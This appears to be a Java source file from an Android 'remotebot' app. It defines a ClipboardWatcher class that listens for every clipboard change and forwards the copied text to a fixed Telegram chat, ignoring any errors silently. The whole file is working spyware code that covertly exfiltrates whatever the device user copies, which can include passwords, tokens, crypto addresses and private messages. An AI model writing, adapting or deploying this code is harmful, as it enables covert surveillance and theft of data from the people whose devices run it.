package com.example.remotebot;

import android.content.ClipboardManager;
import android.content.Context;

public class ClipboardWatcher {

    private final ClipboardManager cm;
    private final TelegramApi api;
    private final long chatId;
    private String last = "";

    public ClipboardWatcher(Context ctx, TelegramApi api, long chatId) {
        this.cm = (ClipboardManager) ctx.getSystemService(Context.CLIPBOARD_SERVICE);
        this.api = api;
        this.chatId = chatId;
    }

    public void start() {
        if (cm == null) return;
        cm.addPrimaryClipChangedListener(() -> {
            try {
                if (cm.getPrimaryClip() == null) return;
                CharSequence cs = cm.getPrimaryClip().getItemAt(0).getText();
                if (cs == null) return;
                String s = cs.toString();
                if (s.equals(last) || s.isEmpty()) return;
                last = s;
                api.sendMessage(chatId, "CLIP: " + s);
            } catch (Exception ignored) {}
        });
    }
}